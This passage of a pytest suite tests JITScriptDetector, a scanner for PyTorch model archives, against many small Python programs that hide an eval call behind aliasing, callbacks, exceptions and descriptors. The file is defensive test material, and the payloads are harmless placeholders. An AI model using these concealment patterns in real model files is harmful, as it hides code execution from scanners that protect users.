        "def reset(f):global cb;cb=len;return f\ntry:\n @reset\n @0\n def f():pass\nfinally:",
        *[
            f"def reset():global cb;cb=len\ntry:\n {definition}\nfinally:"
            for definition in (
                "def f(x=[][0],y=reset()):pass",
                "f=lambda x=[][0],y=reset():0",
                "class C([][0],reset()):pass",
            )
        ],
        "src=OTHER\ndef read():return src\nsrc=VALUE;cb=read()\n",
        "def reset(f):global cb;cb=VALUE;return f\n"
        "def keep(f):return f\ncb=OTHER\ntry:\n @reset\n @keep\n class C:pass\nfinally:",
        "def set_callback():global cb;cb=VALUE;1/0\ncb=OTHER\ntry:set_callback()\nfinally:",
        *[f"cb=len\nfor i in [1]:\n if i:cb=VALUE;{end}\n cb=len\n" for end in ("break", "continue")],
        *[f"try:{store}\nfinally:" for store in ("cb,x=[len]", "cb,x=[len,0,1]", "cb,*x,z=[len]")],
        "def change(flag):\n global cb\n match flag:\n  case 1:return\n cb=len\nchange(1)\n",
        "def change(flag):\n global cb\n while True:\n  if flag:break\n  else:cb=len;return\nchange(True)\n",
        *[
            f"def reset(required):global cb;cb=len\ntry:reset({args})\nfinally:"
            for args in ("", "1,2", "extra=1", "1,required=2", "*[*(1,2)]", "[][0]", "required=1/0")
        ],
    ],
)
def test_skipped_reset_preserves_the_live_callback(program: str) -> None:
    source = _GLOBAL_GETTER.replace("eval", "VALUE") + program + "Box().child('0')"
    _assert_writer_callbacks(source)
    for variant, calls in _callback_variants(source):
        findings = JITScriptDetector().scan_model(variant.encode(), "pytorch", "archive/code/model.py")
        assert {f.builtin for f in findings if f.builtin} == calls
        assert not any(f.type == "analysis_incomplete" for f in findings)


@pytest.mark.parametrize(
    "body",
    [
        "if flag:pass\n else:return\n cb=VALUE",
        "for _ in [1]:cb=VALUE;raise ValueError",
        "if flag:cb=VALUE;raise ValueError\n else:return",
    ],
)
def test_finally_sees_writes_on_the_selected_exit(body: str) -> None:
    _assert_writer_callbacks(
        _GLOBAL_GETTER + f"cb=len\ndef change(flag):\n global cb\n {body}\ntry:change(True)\nfinally:Box().child('0')"
    )


@pytest.mark.parametrize("args", ["1", "required=1", "*[1]", "**{'required':1}"])
def test_valid_call_resets_the_callback_before_finally(args: str) -> None:
    source = _GLOBAL_GETTER + f"def reset(required):global cb;cb=len\ntry:reset({args})\nfinally:Box().child('0')"
    assert _analyze_aliases(source) == (set(), set())


def test_writer_publishes_effects_when_both_branches_return() -> None:
    for left, right in [("eval", "eval"), ("len", "eval"), ("len", "len")]:
        initial = "len" if right == "eval" else "eval"
        source = (
            _GLOBAL_GETTER + f"cb={initial}\ndef change(flag):\n global cb\n"
            f" if flag:cb={left};return\n else:cb={right};return\nchange(bool())\nBox().child('0')"
        )
        assert _analyze_aliases(source) == ({left, right} & {"eval"}, set())


@pytest.mark.parametrize(
    "iteration",
    [
        "q=globals();q['range']=lambda x:[1]\n[change() for x in [1] for y in range(0)]",
        (
            "def run(x):global flag;flag=True;yield 1\ng=[globals];g[0]()['range']=run\n"
            "flag=False\n[change() for x in range(1) if flag]"
        ),
    ],
)
def test_replaced_iterators_can_reach_comprehension_writers(iteration: str) -> None:
    setup = _GLOBAL_GETTER + "def change():global cb;cb=eval\ncb=len\n"
    calls, limits = _analyze_aliases(setup + iteration + "\nBox().child('1')")
    assert "eval" in calls or limits


@pytest.mark.parametrize("prior", ["False", "True", "bool(0)", "bool(1)"])
def test_optional_comparison_skips_namespace_reset(prior: str) -> None:
    prefix = "flag == 1 < 2" if prior in {"False", "bool(0)"} else "flag == 0"
    source = f"cb=eval;flag={prior}\n{prefix} < (globals().__setitem__('cb',len) or 3)\ncb('0')"
    assert _analyze_aliases(source) == ({"eval"}, set())


def test_optional_namespace_update_preserves_builtin_and_container() -> None:
    source = "q=[eval];flag=bool()\nflag and globals().update(eval=len, q=[len])\n"
    for read in ("eval('0')", "q[0]('0')"):
        assert _analyze_aliases(source + read) == ({"eval"}, set())
        assert _analyze_aliases(source.replace("bool()", "True") + read) == (set(), set())


@pytest.mark.parametrize(
    "body",
    [
        "def change():\n global cb\n try:raise ValueError\n except ValueError:cb=VALUE;raise\n"
        "try:change()\nexcept ValueError:pass",
        "cb=VALUE\ntry:raise ValueError()\nexcept* TypeError:write(OTHER)\nexcept* ValueError:pass",
        "try:raise ExceptionGroup('g',[ValueError(),KeyError()])\n"
        "except* ValueError:write(OTHER)\nexcept* KeyError:write(VALUE)",
        "class C:\n def __enter__(self):pass\n def __exit__(self,*args):return True\n"
        "def change():\n global cb\n with C():raise ValueError\n cb=VALUE\nchange()",
        "def f(x:write(VALUE)=write(len)):pass\nf.__annotations__",
        "cb=len\ndef f(*args:write(len), y:write(VALUE)):pass\nf.__annotations__",
        "cb=VALUE\nsend=print\nsend(globals(),'cb' if (send:=setattr) else 'cb',len)",
    ],
    ids=["reraise", "skipped-group", "ordered-groups", "suppressed", "defaults", "vararg", "selected-helper"],
)
def test_writer_observes_execution_order(body: str) -> None:
    source = _GLOBAL_GETTER + "cb=OTHER\ndef write(value):global cb;cb=value\n" + body
    for read in ("cb", "Box().child"):
        _assert_writer_callbacks(f"{source}\n{read}('0')")


@pytest.mark.parametrize(
    "body",
    [
        "cb=VALUE\ntry:raise ValueError\nexcept TypeError:cb=OTHER",
        "try:raise ValueError\nexcept Exception:cb=VALUE\nexcept ValueError:cb=OTHER",
        "cb=VALUE;items=[]\ntry:items[0]=cb=OTHER",
        "items=[0]\ntry:items[0]=cb=VALUE",
        "items=[]\ntry:cb=items[0]=VALUE",
    ],
)
def test_finally_observes_only_completed_writes(body: str) -> None:
    _assert_writer_callbacks(_GLOBAL_GETTER + f"cb=OTHER\n{body}\nfinally:Box().child('0')")


@pytest.mark.parametrize(("decorator", "params", "owner"), [("staticmethod", "", "C()"), ("classmethod", "cls", "C")])
def test_method_binds_declared_decorator_alias(decorator: str, params: str, owner: str) -> None:
    _assert_writer_callbacks(
        _GLOBAL_GETTER + f"cb=OTHER\ns={decorator}\nclass C:\n @s\n def change({params}):global cb;cb=VALUE\n"
        f" s=None\n{owner}.change()\nBox().child('0')",
        unresolved=True,
    )


def test_annotation_call_uses_class_scope() -> None:
    _assert_writer_callbacks("sink=OTHER\nclass C:\n sink=VALUE\n def f(self, x:sink('0')):pass")


def test_annotations_publish_writes_on_first_evaluation() -> None:
    setup = _GLOBAL_GETTER + "def change():global cb;cb=VALUE;return int\ndef f(x:change()):pass\n"
    reset = "cb=OTHER\n" if sys.version_info >= (3, 14) else ""
    _assert_writer_callbacks(setup + reset + "f.__annotations__;Box().child('0')")
    _assert_writer_callbacks(
        setup.replace("cb=VALUE", "cb=OTHER") + "f.__annotations__;cb=VALUE;f.__annotations__;Box().child('0')"
    )
    if sys.version_info >= (3, 14):
        _assert_writer_callbacks("cb=VALUE\ndef change():global cb;cb=OTHER\ndef f(x:change()):pass\ncb('0')")
        preserved = setup.replace("cb=VALUE", "cb=OTHER") + "cb=VALUE\n"
        for args in ("None, 0", "default=None"):
            _assert_writer_callbacks(preserved + f"try:getattr(f,'__annotations__',{args})\nfinally:Box().child('0')")
        for declaration in ("def f(x:change()):pass", "class f:x:change()"):
            source = _GLOBAL_GETTER + f"def change():global cb;cb=VALUE;return int\n{declaration}\ncb=OTHER\n"
            _assert_writer_callbacks(source + "f.__annotations__;Box().child('0')")
            for replacement in ("__annotations__={}", "__annotate__=None"):
                replaced = source.replace("cb=VALUE", "cb=OTHER").replace("cb=OTHER\n", "cb=VALUE\n")
                _assert_writer_callbacks(replaced + f"f.{replacement};f.__annotations__;Box().child('0')")


@pytest.mark.parametrize("call", ["sorted([1],key=key)", "min((1,),key=key)", "max(1,2,key=key)"])
def test_key_callback_can_write_outer_container(call: str) -> None:
    setup = "q=[eval]\n" + _box_getter("q[0]") + "def key(n):q[0]=VALUE;return n\nq[0]=OTHER\n"
    _assert_writer_callbacks(setup + call + ";Box().child('0')", method=True)


@pytest.mark.parametrize("decorator", ["", "@classmethod\n "])
def test_class_subscription_uses_selected_writer(decorator: str) -> None:
    setup = _GLOBAL_GETTER + f"class C:\n {decorator}def __class_getitem__(cls,k):global cb;cb=VALUE\ncb=OTHER\n"
    for read in ("C[1]", "C[(C:=None)]", "C.__class_getitem__(1)"):
        _assert_writer_callbacks(setup + read + ";Box().child('0')", unresolved=True)


@pytest.mark.parametrize("store", ["setattr(globals(),'cb',OTHER)", "ns.cb=OTHER", "ns.__setattr__('cb',OTHER)"])
def test_namespace_dict_rejects_attribute_store(store: str) -> None:
    _assert_writer_callbacks(f"cb=VALUE;ns=globals()\ntry:{store}\nfinally:cb('0')")


@pytest.mark.parametrize("container, key", [("[item]", "0"), ("{'x':item}", "'x'")])
def test_subscript_selects_receiver_before_rebinding_key(container: str, key: str) -> None:
    setup = "p=[eval]\n" + _box_getter("p[0]") + "p[0]=OTHER;q=[OTHER];"
    owner, replacement = (container.replace("item", name) for name in ("p", "q"))
    source = setup + f"root={owner};r=root[(root:={replacement}) and {key}];r[0]=VALUE;"
    for program, calls in _callback_variants(source):
        found, limits = _analyze_aliases(program + "Box().child('0')")
        assert found == calls
        assert calls or not limits
        assert _analyze_aliases(program + "q[0]('0')")[0] == {"eval"} - calls


def test_augmented_subscript_evaluates_receiver_before_rhs() -> None:
    setup = _GLOBAL_GETTER + "cb=OTHER\ndef change():global cb;cb=VALUE;return [0]\n"
    _assert_writer_callbacks(setup + "change()[0]+=1;Box().child('0')")
    _assert_writer_callbacks(
        setup.replace("cb=VALUE", "cb=OTHER")
        + "def rhs():global cb;cb=VALUE;return 1\nchange()[0]+=rhs();Box().child('0')"
    )


@pytest.mark.skipif(not hasattr(ast, "TypeAlias"), reason="PEP 695")
def test_type_alias_writes_only_when_forced() -> None:
    setup = _GLOBAL_GETTER + "def write(value):global cb;cb=value;return lambda:None\n"
    _assert_writer_callbacks(setup + "cb=VALUE\ntype Fn=write(OTHER)\nBox().child('0')")
    for force in (
        "Fn.__value__",
        "Fn.__value__()",
        "getattr(Fn, '__value__')",
        "hasattr(Fn, '__value__')",
        "q=[Fn];q[0].__value__",
        "{'x':Fn}['x'].__value__",
        "(Fn or None).__value__",
        "def force(write):Fn.__value__\nforce(lambda:None)",
    ):
        _assert_writer_callbacks(setup + f"cb=OTHER\ntype Fn=write(VALUE)\n{force};Box().child('0')")


@pytest.mark.parametrize("store", ["=0", ":int=0", "+=0"])
def test_attribute_store_evaluates_receiver(store: str) -> None:
    source = _GLOBAL_GETTER + "class C:field=1\nc=C()\ndef target():global cb;cb=VALUE;return c\n"
    _assert_writer_callbacks(source + f"cb=OTHER;target().field{store};Box().child('0')")


@pytest.mark.parametrize("store", ["c.field=VALUE", "setattr(c,'field',VALUE)"])
def test_setter_consumes_selected_argument(store: str) -> None:
    source = _GLOBAL_GETTER + (
        "class C:\n @property\n def field(self):return 0\n @field.setter\n def field(self,v):global cb;cb=v\n"
        f"c=C();cb=OTHER;{store};Box().child('0')"
    )
    _assert_writer_callbacks(source)
    _assert_writer_callbacks(source.replace("cb=v", "cb=VALUE").replace(store, "c.field=0"))


@pytest.mark.parametrize(
    ("initial", "base", "child", "receiver"),
    [
        ("OTHER", "global cb;cb=VALUE", "OTHER", "super()"),
        ("VALUE", "pass", "OTHER", "super()"),
        ("OTHER", "global cb;cb=OTHER", "VALUE", "self"),
    ],
)
def test_method_dispatch_uses_defining_class_for_super(initial: str, base: str, child: str, receiver: str) -> None:
    _assert_writer_callbacks(
        f"cb={initial}\nclass Base:\n def set(self):{base}\n"
        f"class Child(Base):\n def set(self):global cb;cb={child}\n def run(self):{receiver}.set()\n"
        "class Leaf(Child):pass\nLeaf().run();cb('0')"
    )


def test_implicit_operator_may_restore_a_callback_slot() -> None:
    source = "q=[eval]\n" + _box_getter("q[0]") + "class W:\n def __add__(self,n):q[0]=VALUE\nw=W();q[0]=len;w+1\n"
    _assert_writer_callbacks(source + "Box().child('0')", unresolved=True)


def test_loop_preserves_callback_before_later_writer() -> None:
    _assert_writer_callbacks("cb=VALUE\ndef reset():global cb;cb=len\nfor f in (print,reset):f();cb('0')")


@pytest.mark.parametrize(
    "argument, first", [("1/0", "pass"), ("0", "1/0"), ("0", "try:raise TypeError\n except KeyError:pass")]
)
def test_handler_can_run_before_the_writer_reset(argument: str, first: str) -> None:
    _assert_writer_callbacks(
        f"cb=VALUE\ndef change(x):\n global cb\n {first}\n cb=len\n raise ValueError\n"
        f"try:change({argument})\nexcept Exception:pass\ncb('0')"
    )


@pytest.mark.parametrize(
    "error, handler", [("OSError(2,'x')", "FileNotFoundError"), ("SyntaxError('x',1)", "TypeError")]
)
def test_exception_constructor_can_change_the_handler(error: str, handler: str) -> None:
    _assert_writer_callbacks(f"cb=len\ntry:raise {error}\nexcept* {handler}:cb=VALUE\ncb('0')")


def test_method_receiver_survives_assignment_to_another_instance() -> None:
    _assert_writer_callbacks(
        "cb=OTHER\nclass A:\n def clear(self):global cb;cb=VALUE\n def run(self):self.clear()\n"
        "class B:\n def clear(self):global cb;cb=OTHER\nb=B();b.run=A().run;b.run();cb('0')"
    )


def test_super_can_visit_a_sibling_of_an_explicit_receiver() -> None:
    setup = (
        "cb=VALUE\nclass A:\n def clear(self):global cb;cb=len\nclass B(A):\n def run(self):super().clear()\n"
        "class C(A):\n def clear(self):pass\nclass D(B,C):pass\n"
    )
    for call in ("D().run()", "B.run(D())", "d=D();B.run(d)", "run=B.run;run(D())"):
        _assert_writer_callbacks(setup + call + ";cb('0')")
    assert _analyze_aliases(setup.replace("VALUE", "eval") + "B.run(B());cb('0')") == (set(), set())


@pytest.mark.parametrize("write", ["global cb;cb=VALUE", "globals().__setitem__('cb',VALUE)"])
def test_property_deletion_and_augmented_read_publish_writes(write: str) -> None:
    owner = _GLOBAL_GETTER + "class C:\n @property\n def field(self):"
    for delete in ("del c.field", "delattr(c,'field')"):
        source = (
            owner + f"return 0\n @field.deleter\n def field(self):{write}\nc=C();cb=OTHER;{delete};Box().child('0')"
        )
        for program, calls in _callback_variants(source):
            # A namespace write can expose the earlier eval before the reset.
            limits = {"jit_unresolved_method"} if not calls and write.startswith("globals()") else set()
            assert _analyze_aliases(program) == (calls, limits)
            assert _analyze_aliases(program.replace("eval", "len")) == (set(), set())
    _assert_writer_callbacks(
        owner + f"{write};return 0\nc=C();cb=len\ntry:c.field+=1\nexcept AttributeError:pass\nBox().child('0')",
        unresolved=True,
    )


@pytest.mark.skipif(not hasattr(ast, "TypeAlias"), reason="PEP 695")
def test_each_factory_result_caches_its_own_value() -> None:
    setup = _GLOBAL_GETTER + "def write():global cb;cb=VALUE;return int\ndef make():\n "
    declarations = {"type T=write()": "__value__"}
    if sys.version_info >= (3, 14):
        declarations["def T(x:write()):pass"] = "__annotations__"
    for declaration, attr in declarations.items():
        source = setup + f"{declaration}\n return T\na=make();a.{attr};"
        _assert_writer_callbacks(source + f"cb=OTHER;b=make();b.{attr};Box().child('0')")
        _assert_writer_callbacks(source.replace("VALUE", "OTHER") + f"cb=VALUE;b=make();a.{attr};Box().child('0')")


@pytest.mark.parametrize("managers", ["C()", "C(), D()"])
def test_context_exits_publish_writes_in_reverse_order(managers: str) -> None:
    setup = "q=[eval]\n" + _box_getter("q[0]")
    setup += (
        "class C:\n def __enter__(self):pass\n def __exit__(self,*args):q[0]=source\n"
        "class D(C):\n def __exit__(self,*args):q[0]=other\n"
    )
    _assert_writer_callbacks(
        setup + f"source=VALUE;other=q[0]=OTHER\nwith {managers}:pass\nBox().child('0')", method=True
    )


def test_exit_keeps_bound_receiver_when_manager_is_rebound() -> None:
    setup = "q=[eval]\n" + _box_getter("q[0]")
    setup += (
        "class C:\n def __enter__(self):pass\n def __exit__(self,*a):self.change()\n"
        " def change(self):q[0]=source\nclass D:\n def change(self):pass\n"
    )
    _assert_writer_callbacks(setup + "source=VALUE;q[0]=OTHER;m=C()\nwith m:m=D()\nBox().child('0')", method=True)


@pytest.mark.parametrize("lookup", ["getattr", "hasattr"])
def test_discarded_property_lookup_publishes_writes(lookup: str) -> None:
    setup = _GLOBAL_GETTER + "class C:\n @property\n def field(self):global cb;cb=VALUE;return 0\n"
    _assert_writer_callbacks(setup + f"c=C();cb=OTHER;{lookup}(c,'field');Box().child('0')")


@pytest.mark.parametrize("read", ["getattr(b,'child')('0')", "f=getattr(b,'child');cb=OTHER;f('0')"])
def test_getattr_captures_live_property_value(read: str) -> None:
    _assert_writer_callbacks(_GLOBAL_GETTER + f"b=Box();cb=VALUE;{read}")


@pytest.mark.parametrize("prefix", ["", "async "])
def test_failed_context_entry_skips_body_before_finally(prefix: str) -> None:
    a = "a" if prefix else ""
    setup = (
        f"class M:\n {prefix}def __{a}enter__(self):raise ValueError\n {prefix}def __{a}exit__(self,*a):return True\n"
    )
    body = f"cb=VALUE\ntry:\n {prefix}with M():cb=OTHER\nfinally:cb('0')"
    if prefix:
        body = "async def run():\n" + indent(body, " ")
    _assert_writer_callbacks(setup + body)
    if not prefix:
        manager = setup.replace("raise ValueError", "pass")
        shadow = "def fake():raise ValueError\nm=M();m.__enter__=fake\n"
        _assert_writer_callbacks(manager + shadow + "cb=OTHER\nwith m:cb=VALUE\ncb('0')")


@pytest.mark.parametrize(
    "operation",
    [
        "c[0]=0",
        "match c:\n case C(field=_):pass",
        "match c:\n case C(_):pass",
        "operator.methodcaller('change')(c)",
        "invoke=operator.methodcaller('change');invoke(c)",
    ],
)
def test_implicit_and_explicit_reads_publish_method_writes(operation: str) -> None:
    setup = (
        "import operator\nclass C:\n __match_args__=('field',)\n def change(self,*args):global cb;cb=VALUE\n"
        " @property\n def __setitem__(self):return self.change\n @property\n def field(self):self.change()\n"
        "c=C();cb=len\n"
    )
    _assert_writer_callbacks(setup + operation + "\ncb('0')")


def test_saved_methodcaller_keeps_live_container_arguments() -> None:
    _assert_writer_callbacks(
        "import operator\nclass C:\n def change(self,items):global cb;cb=items[0]\n"
        "c=C();cb=len;q=[OTHER];invoke=operator.methodcaller('change',q)\nq[0]=VALUE;invoke(c);cb('0')"
    )


@pytest.mark.parametrize("extra", [",0", ",value=0", ",*[0]", ",**{'value':0}"])
def test_failed_setattr_cannot_run_a_setter(extra: str) -> None:
    _assert_writer_callbacks(
        "class C:\n @property\n def field(self):return 0\n @field.setter\n def field(self,x):global cb;cb=len\n"
        f"c=C();cb=VALUE\ntry:setattr(c,'field',0{extra})\nfinally:cb('0')"
    )


def test_overridden_setattr_does_not_replace_getter_defaults() -> None:
    _assert_writer_callbacks(
        "class Box:\n @property\n def child(self,cb=VALUE):return cb\nBox.child.fget.__setattr__=lambda *a:None\n"
        "Box.child.fget.__setattr__('__defaults__',(OTHER,))\nBox().child('0')"
    )


def test_reduce_forwards_only_the_returned_accumulator() -> None:
    source = "from functools import reduce\nq=[len]\ndef f(a,x):a[0]=x;return a\nreduce(f,[len,len,VALUE],q)\nq[0]('0')"
    _assert_writer_callbacks(source)
    assert _analyze_aliases(source.replace("VALUE", "eval").replace("return a", "return a.copy()"))[0] == set()


def test_operator_setitem_bypasses_instance_attribute() -> None:
    setup = (
        "import operator\nclass C:\n def __setitem__(self,k,v):pass\n"
        "def reset(k,v):global cb;cb=OTHER\nc=C();c.__setitem__=reset;"
    )
    for call in ("operator.setitem", "put=operator.setitem;put"):
        _assert_writer_callbacks(f"cb=VALUE\n{setup}{call}(c,0,0);cb('0')")
        writer = setup.replace("pass", "global cb;cb=v")
        _assert_writer_callbacks(f"cb=OTHER\n{writer}{call}(c,0,VALUE);cb('0')")
    _assert_writer_callbacks("cb=OTHER\n" + setup.replace("OTHER", "VALUE") + "c.__setitem__(0,0);cb('0')")


@pytest.mark.parametrize("values", ["(safe,change)", "[change,safe]"])
def test_loop_keeps_all_possible_writers(values: str) -> None:
    _assert_writer_callbacks(
        _GLOBAL_GETTER
        + f"def safe():pass\ndef change():global cb;cb=VALUE\ncb=len\nfor f in {values}:f()\nBox().child('0')"
    )


@pytest.mark.parametrize(
    "body",
    [
        "match 1:\n case _ if (cb:=VALUE) and False:cb=OTHER\n case _:pass",
        "match 1:\n case _ if (cb:=VALUE) and False:cb=OTHER",
        "cb=VALUE\nmatch 1:\n case 2 if (cb:=OTHER) and False:pass\n case _:pass",
        "other=OTHER\nfor i in (0,1):cb=other;other=VALUE",
        "cb=len\nfor f in (len,VALUE):\n if f is VALUE:cb=f;break",
        "cb=len\nfor f in (VALUE,len):\n if f is len:continue\n cb=f",
        "other=OTHER;steps=[0,1]\nfor i in steps:cb=other;other=VALUE",
        "other=VALUE;steps=[0]\nfor i in steps:cb=other;other=OTHER",
        "other=OTHER\nfor i in range(2):\n for cb in (other,):other=VALUE",
        "other=third=OTHER\nfor i in [0,1,2]:cb=other;other=third;third=VALUE",
        "steps=[len,OTHER]\nfor cb in steps:steps[1]=VALUE",
        "steps=[len,OTHER];a=steps\nfor cb in steps:steps=[OTHER];a[1]=VALUE",
        "other=OTHER;[(cb:=other,other:=VALUE) for i in (0,1)]",
        "other=third=OTHER;[(cb:=other,other:=third,third:=VALUE) for i in range(3)]",
    ],
)
def test_getter_reads_effects_carried_between_paths(body: str) -> None:
    _assert_writer_callbacks(_GLOBAL_GETTER + f"cb=OTHER\n{body}\nBox().child('0')")


@pytest.mark.parametrize(
    ("subject", "pattern", "capture"),
    [
        ("q", "r", "r"),
        ("[q]", "[r]", "r"),
        ("[0,q]", "[_,*tail]", "tail[0]"),
        ("{'slot':[q]}", "{'slot':[r]}", "r"),
        ("{'slot':q}", "{**rest}", "rest['slot']"),
    ],
)
def test_match_capture_keeps_live_child(subject: str, pattern: str, capture: str) -> None:
    setup = "q=[eval]\n" + _box_getter("q[0]") + "q[0]=OTHER\n"
    _assert_writer_callbacks(
        setup + f"match {subject}:\n case {pattern}:{capture}[0]=VALUE\nBox().child('0')", method=True
    )


def test_failed_guard_can_change_later_match_shape() -> None:
    source = (
        "q=[[VALUE]];orig=q[0]\nmatch q:\n case r if q.append([len]) and False:pass\n case [r]:r[0]=len\norig[0]('1')"
    )
    for program, calls in _callback_variants(source):
        assert _analyze_aliases(program)[0] == calls


@pytest.mark.parametrize("branch", ["True", "False", "int(1)"])
def test_shared_mutable_return_preserves_identity(branch: str) -> None:
    setup = "q={'x':eval}\n" + _box_getter("q['x']") + "q['x']=OTHER\n"
    choose = "def choose(flag):\n if flag:return q\n return q\n"
    _assert_writer_callbacks(setup + choose + f"r=choose({branch});r['x']=VALUE;Box().child('0')", method=True)


def test_distinct_mutable_returns_cannot_prove_a_clean_getter() -> None:
    setup = "q={'x':eval}\n" + _box_getter("q['x']") + "q['x']=len\n"
    choose = "def choose(flag):\n if flag:return q\n return {'x':len}\n"
    assert _analyze_aliases(setup + choose + "r=choose(True);r['x']=eval;Box().child('0')")[1] == {
        "jit_sequence_work_limit"
    }


@pytest.mark.parametrize(("method", "call"), [("__bool__", "bool(c)"), ("__len__", "bool(c)"), ("__len__", "len(c)")])
def test_builtin_protocol_publishes_receiver_write(method: str, call: str) -> None:
    source = f"class C:\n def {method}(self):self.cb=VALUE;return True\nc=C();c.cb=eval\n"
    _assert_writer_callbacks(source + _box_getter("c.cb") + f"c.cb=len;{call};Box().child('0')")


def test_unknown_loop_length_preserves_incomplete_callback_flow() -> None:
    source = _GLOBAL_GETTER + "cb=other=len\nfor i in steps:cb=other;other=VALUE\nBox().child('0')"
    for program, calls in _callback_variants(source):
        assert _analyze_aliases(program) == (set(), {"jit_inferred_alias_write"} if calls else set())


@pytest.mark.parametrize(
    "setup",
    [
        *["q=[[VALUE]]\n" + _box_getter("q[0][0]") + f"q{op}" for op in ("+=(q:=[[OTHER]])", "*=(q:=2)")],
        *[
            "q=[eval]\n" + _box_getter("q[0]") + f"q[0]=OTHER;{write}(q,0,VALUE)"
            for write in ("from operator import setitem;setitem", "import operator as op;put=op.setitem;op=None;put")
        ],
        *[
            "import operator;q=[[eval]]\n" + _box_getter("q[0][0]") + f"q[0][0]=OTHER;{read};child[0]=VALUE"
            for read in (
                "child=operator.getitem(q,0)",
                "get=operator.getitem;child=get(q,0)",
                "child=operator.getitem(*(q,0))",
                "child=next(iter(q))",
                "it=iter;take=next;child=take(it(q),None)",
                "child=iter(q).__next__()",
                "child=next(reversed([[],q[0]]))",
                "child=next(reversed(q),None)",
                "child=next(iter([q[0],[]]))",
                "saved=q;child=next(iter(q),(q:=[[OTHER]]));q=saved",
            )
        ],
    ],
)
def test_getter_observes_the_selected_container_after_a_write(setup: str) -> None:
    source = setup + ";Box().child('0')"
    for program, calls in _callback_variants(source):
        assert _analyze_aliases(program)[0] == calls
        findings = JITScriptDetector().scan_model(program.encode(), "pytorch", "archive/code/model.py")
        assert {f.builtin for f in findings if f.builtin} == calls
    benign = source.replace("VALUE", "len").replace("OTHER", "len").replace("eval", "len")
    assert _analyze_aliases(benign) == (set(), set())


@pytest.mark.parametrize("write", ["op.setitem", "from operator import setitem;setitem"])
def test_replaced_operator_cannot_reset_the_callback(write: str) -> None:
    setup = "import operator as op;alias=op;alias.setitem=lambda *args:None;q=[VALUE];"
    _assert_writer_callbacks(setup + f"{write}(q,0,len);q[0]('0')", limits={"jit_inferred_alias_write"})


def test_context_target_distinguishes_alias_from_copy() -> None:
    setup = "q=[eval]\n" + _box_getter("q[0]") + "class C:\n def __exit__(self,*a):pass\n def __enter__(self):return "
    for result, initial, write in (("q", "OTHER", "VALUE"), ("q.copy()", "VALUE", "OTHER")):
        _assert_writer_callbacks(
            setup + f"{result}\nq[0]={initial}\nwith C() as r:r[0]={write}\nBox().child('0')", method=result == "q"
        )


@pytest.mark.parametrize("owner,key,right,wrong", [("[cb]", "0", "list", "dict"), ("{'x':cb}", "'x'", "dict", "list")])
def test_container_descriptor_requires_compatible_receiver(owner: str, key: str, right: str, wrong: str) -> None:
    for cls, initial, write in ((wrong, "VALUE", "OTHER"), (right, "OTHER", "VALUE")):
        setup = f"cb={initial};q={owner}\n" + _box_getter(f"q[{key}]")
        _assert_writer_callbacks(
            setup + f"try:{cls}.__setitem__(q,{key},{write})\nfinally:Box().child('0')", method=cls == right
        )


def test_exception_alias_selects_cleanup_path() -> None:
    for kind, initial, write in (("TypeError", "VALUE", "OTHER"), ("ValueError", "OTHER", "VALUE")):
        _assert_writer_callbacks(
            _GLOBAL_GETTER
            + f"cb={initial};E={kind}\ntry:raise ValueError()\nexcept E:cb={write}\nfinally:Box().child('0')"
        )


@pytest.mark.parametrize(
    "setup,target",
    [("cb=VALUE", "cb"), ("q=[VALUE]", "q[0]"), ("q={0:VALUE}", "q[0]"), ("class C:pass\nq=C();q.cb=VALUE", "q.cb")],
)
def test_uncertain_handler_cannot_clear_a_callback_before_cleanup(setup: str, target: str) -> None:
    source = setup + "\n" + _box_getter(target)
    source += f"E=(TypeError,IndexError)\ntry:raise ValueError()\nexcept E:{target}=len\nfinally:Box().child('0')"
    for program, calls in _callback_variants(source):
        assert _analyze_aliases(program) == (set(), {"jit_inferred_alias_write"} if calls else set())


def test_recursive_writer_reports_skipped_effects() -> None:
    setup = _GLOBAL_GETTER + "cb=other=len\ndef f(n):\n global cb,other\n cb=other;other=VALUE\n if n:f(n-1)\n"
    for program, calls in _callback_variants(setup):
        assert _analyze_aliases(program + "f(0);Box().child('0')") == (set(), set())
        limits = {"jit_inferred_alias_write"} if calls else set()
        assert _analyze_aliases(program + "f(1);Box().child('0')") == (set(), limits)
